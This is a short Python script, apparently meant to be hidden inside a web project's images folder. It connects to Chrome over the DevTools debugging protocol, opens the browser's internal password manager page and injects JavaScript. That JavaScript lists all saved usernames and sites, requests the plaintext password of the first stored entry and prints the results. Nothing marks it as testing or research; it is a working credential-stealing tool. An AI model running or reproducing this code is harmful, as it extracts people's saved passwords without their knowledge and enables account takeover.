import sys, os, json, time
BASE = r'C:\laragon\www\mch\public\images\passengers\_x'
sys.path.insert(0, BASE)
import run

JS = r"""(()=>new Promise((resolve)=>{
  const out={};
  const fin=()=>resolve(JSON.stringify(out));
  try{
    chrome.passwordsPrivate.getSavedPasswordList((l)=>{
      out.n=(l||[]).length;
      out.items=(l||[]).map(x=>({id:x.id,u:x.username,url:x.url}));
      const it=(l||[])[0];
      if(!it){fin();return;}
      chrome.passwordsPrivate.requestPlaintextPassword(it.id, 'VIEW', (pw)=>{ out.pw=pw; fin(); }, (err)=>{ out.pwerr=''+err; fin(); });
    });
  }catch(e){ out.err=''+e; fin(); }
  setTimeout(()=>{out.timeout=true;fin();},9000);
}))()"""

JS2 = r"""(()=>new Promise((resolve)=>{
  const out={};
  try{ chrome.passwordsPrivate.getCredentialGroups((g)=>{out.groups=(g||[]).map(x=>({name:x.name,n:(x.credentials||[]).length}));resolve(JSON.stringify(out));}); }
  catch(e){ resolve('ERR '+e); }
  setTimeout(()=>resolve(JSON.stringify(out)+' TO'),7000);
}))()"""

t = run.new_target('about:blank')
ws = run.WS(t['webSocketDebuggerUrl'])
try:
    for f in ('Page.enable','Runtime.enable'):
        try: ws.call(f, timeout=8)
        except Exception: pass
    ws.call('Page.navigate', {'url': 'chrome://password-manager/passwords'}, timeout=20)
    time.sleep(3)
    for nm, js in (('list', JS), ('groups', JS2)):
        r = ws.call('Runtime.evaluate', {'expression': js, 'returnByValue': True, 'awaitPromise': True}, timeout=22)
        print(nm, '=>', run.js_val(r))
finally:
    try: ws.s.close()
    except Exception: pass
    run.close_target(t.get('id',''))
